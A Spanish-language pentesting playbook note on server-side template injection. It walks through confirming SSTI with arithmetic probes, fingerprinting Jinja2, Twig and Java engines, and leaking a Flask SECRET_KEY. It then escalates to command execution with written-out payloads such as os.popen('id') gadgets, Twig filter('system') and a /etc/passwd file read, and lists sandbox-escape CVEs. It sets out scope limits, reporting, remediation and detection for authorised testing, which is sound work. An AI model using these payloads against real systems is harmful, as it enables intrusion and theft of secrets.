---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - Server-Side/SSTI
  - Tipo/Playbook
Descripción: "El procedimiento completo: confirmar con 7*7, identificar el motor por su aritmética y escalar hasta donde permita el sandbox, sin pasarse de impacto"
Fecha de actualización: 2026-12-27
Nota previa: "[[09 - Detección y telemetría de SSTI]]"
Nota siguiente: ""
Area: "[[SSTI.base|SSTI]]"
---

Las notas anteriores explican cada técnica. Esta es la capa que falta: <mark style="background: #ADCCFFA6;">qué hacer, en qué orden, y qué rama tomar según lo que responde el objetivo</mark>. Para tenerla abierta durante un engagement.

Tres reglas: <mark style="background: #FF5582A6;">**el motor decide el `payload`**</mark> y se identifica con aritmética, no con el catálogo; **la fuga de `SECRET_KEY` ya es impacto suficiente** en la mayoría de informes; y **la frontera de ruido está en el `popen`**, no en el gadget.

# El flujo

```mermaid
flowchart TD
    A["Parámetro que se refleja<br>en la respuesta"] --> B["1 · {{7*7}} y ${7*7}"]
    B --> C{"¿se evalúa?"}
    C -->|"Literal {{7*7}}"| Z["No es SSTI<br>→ ¿XSS? ¿CSTI?"]
    C -->|"No se refleja nada"| Y["SSTI ciega:<br>OOB o retardo"]
    C -->|"Sale 49"| D["2 · Identificar el motor"]
    D --> E{"¿{{7*'7'}}?"}
    E -->|"7777777"| F["Jinja2 · Python"]
    E -->|"49"| G["Twig · PHP"]
    D --> H{"¿\${7*7}=49?"}
    H -->|"Sí"| I["Freemarker / Velocity / Mako<br>→ \${7*'7'} los separa"]
    F --> J["3 · Fuga: config.items()<br>→ SECRET_KEY"]
    G --> K["3 · _self · file_excerpt"]
    J --> L{"¿hay filtro<br>o sandbox?"}
    K --> L
    I --> L
    L -->|"No"| M["4 · Gadget → RCE"]
    L -->|"Filtro de caracteres"| N["4 · Tokens a request.args<br>+ |attr + []"]
    L -->|"SandboxedEnvironment"| O["4 · Comprobar versión<br>→ CVE de escape"]
    M --> P["5 · Reporte"]
    N --> P
    O --> P
```

# 1 · Confirmar

```text
{{7*7}}   ${7*7}   {7*7}   #{7*7}   *{7*7}
```

## Señales

| Respuesta | Qué es |
| - | - |
| `49` | <mark style="background: #FFB86CA6;">SSTI confirmada</mark>: se evaluó en el servidor |
| El literal `{{7*7}}` en el HTML | No hay motor server-side. ¿[[00 - Introducción a XSS\|XSS]]? ¿CSTI en el framework del cliente? |
| Error `500` | Sospecha alta; confirma con la aritmética, no con el error |
| Nada se refleja | Ciega: `payload` con retardo o, mejor, **OOB** |

<mark style="background: #8000E1A6;">Exige el **producto**, no la cadena</mark>: ver `49` es la firma; ver `7*7` reflejado no prueba nada.

Para el caso ciego —el input va a una plantilla de email, un PDF o un log— el oráculo es una petición saliente desde el propio `payload`, no un retardo. Es el escenario del reporte de Uber: el `payload` entró por un servicio y se renderizó en **otro**.

# 2 · Identificar el motor

El discriminante entre los dos mayoritarios:

```text
{{7*'7'}}  → 7777777   Jinja2 (Python multiplica str × int)
{{7*'7'}}  → 49        Twig   (PHP convierte y multiplica)
```

Y para el trío que comparte `${7*7}`:

```text
${7*'7'}   → error     Freemarker
${7*'7'}   → 49        Velocity
           Mako se delata por sus bloques <% ... %> junto a ${...}
```

> [!warning]+ No pases al catálogo de payloads sin cerrar este paso
> Los `payloads` de RCE de Freemarker, Velocity y Mako **no se parecen en nada** entre sí. <mark style="background: #FF5582A6;">"Es uno de esos tres" no basta para elegir `payload`</mark>: probar los tres a ciegas son tres excepciones en el log del cliente y tres firmas de WAF, cuando una sola petición con `${7*'7'}` los separa.

# 3 · Fuga antes que ejecución

| Motor | Primer objetivo | Por qué |
| - | - | - |
| **Jinja2** | `{{ config.items() }}` | <mark style="background: #FFB86CA6;">La `SECRET_KEY` permite forjar sesiones de Flask</mark> — ATO sin ejecutar nada |
| **Jinja2** | `{{ lipsum.__globals__["jinja2"].__version__ }}` | Decide si el sandbox es explotable (< 3.1.6) |
| **Twig** | `{{ _self }}` · `{{ "/etc/passwd"\|file_excerpt(1,-1) }}` | `file_excerpt` solo en entornos con el profiler |
| Todos | la versión del motor | Fija qué CVE de escape aplica |

<mark style="background: #8000E1A6;">La fuga de `SECRET_KEY` suele cerrar el informe por sí sola</mark>, con severidad alta y sin haber creado un solo proceso. En un engagement con restricciones de ruido, es donde hay que pararse.

# 4 · Escalar según lo que estorbe

| Obstáculo | Técnica | Nota |
| - | - | - |
| Nada | `{{ cycler.__init__.__globals__.os.popen('id').read() }}` · `{{ lipsum.__globals__.os.popen('id').read() }}` | [[02 - Explotación de SSTI - Jinja2\|02]] |
| Nada (PHP) | `{{ ['id']\|filter('system') }}` · `\|map` · `\|reduce` | [[03 - Explotación de SSTI - Twig\|03]] |
| Filtro de `_`, `.`, comillas o keywords | Tokens a `request.args` + `\|attr` + notación `[]` | [[04 - Evasión de filtros y sandbox en SSTI\|04]] |
| `SandboxedEnvironment` | Comprobar versión → `CVE-2024-56326`, `CVE-2025-27516` | [[04 - Evasión de filtros y sandbox en SSTI\|04]] |
| `SandboxPolicy` de Twig | `CVE-2024-45411`, `CVE-2026-46635`, `CVE-2026-48808` | [[04 - Evasión de filtros y sandbox en SSTI\|04]] |
| Motor de Node | Depende del motor: `parameter pollution`, configuración o CVE | [[06 - Explotación de SSTI en motores de Node\|06]] |

> [!important]+ Los gadgets largos no son "más potentes", son más detectables
> `self.__init__.__globals__.__builtins__.__import__('os')` y `cycler.__init__.__globals__.os` hacen lo mismo. El segundo es más corto, tiene menos dunders y pasa más filtros. <mark style="background: #FF5582A6;">Empieza siempre por el corto</mark>; el largo solo sirve cuando los globales de Jinja no están disponibles. Y si hay filtro, la solución no es ofuscar el gadget: es **no escribirlo** y traerlo de `request.args`.

# 5 · Reporte

| Pieza | Por qué el triaje la pide |
| - | - |
| Petición cruda + respuesta con el `49` | Reproducibilidad |
| **Motor y versión** | Fija la severidad y la corrección |
| El sink exacto, si lo deduces | `render_template_string` vs doble render: el fix es distinto |
| `SECRET_KEY` **redactada** | Prueba la fuga sin entregar la clave en el ticket |
| PoC de ejecución mínima (`id`) | Suficiente para clase RCE |
| Si hay sandbox, el CVE que usaste | Convierte "SSTI" en "SSTI + motor sin parchear" |
| Corrección | Input como valor, nunca como plantilla; aislar el renderizador; ≥ Jinja2 3.1.6 / Twig 3.27.0 → [[07 - Prevención de SSTI\|07]] |
| Detección recomendada | Alertar ante excepciones del motor → [[09 - Detección y telemetría de SSTI\|09]] |
| Qué dejaste persistido | Un `{{7*7}}` en un nombre de perfil se queda ahí |

> [!danger]+ Los tres límites de alcance
> - **`SECRET_KEY`**: con ella se forjan sesiones de cualquier usuario. Demuestra que puedes leerla, no la uses, y **redáctala** en el informe.
> - **RCE**: `id` y parar. Nada de shells ni persistencia.
> - **`config.items()` de una app real**: devuelve credenciales de base de datos y claves de API de terceros. Es fuga de secretos de terceros; captura lo mínimo y no las pruebes.

# Criterio de abandono

- Ninguna sintaxis se evalúa en ningún parámetro → no hay motor en ese camino. Antes de cerrar, prueba el flujo **asíncrono** (email, PDF, informe) y mira el Collaborator.
- Se evalúa pero el sandbox está al día y el filtro es allowlist → reporta la SSTI con el impacto real (fuga, no RCE). <mark style="background: #FFB8EBA6;">Sigue siendo un hallazgo serio</mark>: el sandbox ha caído cinco veces en tres años.
- El motor es logic-less (Mustache, Liquid, Handlebars sin helpers) → el techo es fuga del contexto. Documenta qué variables expone y cierra.
- El `payload` del catálogo falla y el motor es otro del que creías → vuelve al paso 2; no es un filtro.

> [!info]+ Notas que sostienen cada paso
> [[00 - Motores de plantillas e introducción a SSTI|00 · valor vs plantilla]] · [[01 - Identificación de SSTI|01 · árbol de motores]] · [[02 - Explotación de SSTI - Jinja2|02 · Jinja2]] · [[03 - Explotación de SSTI - Twig|03 · Twig]] · [[04 - Evasión de filtros y sandbox en SSTI|04 · filtros, sandbox y CVE]] · [[05 - SSTI en motores de JavaScript y .NET|05 · Node y .NET]] · [[06 - Explotación de SSTI en motores de Node|06 · los CVE de Node]] · [[07 - Prevención de SSTI|07 · corrección]] · [[08 - Arsenal de herramientas SSTI|08 · SSTImap]] · [[09 - Detección y telemetría de SSTI|09 · telemetría]].
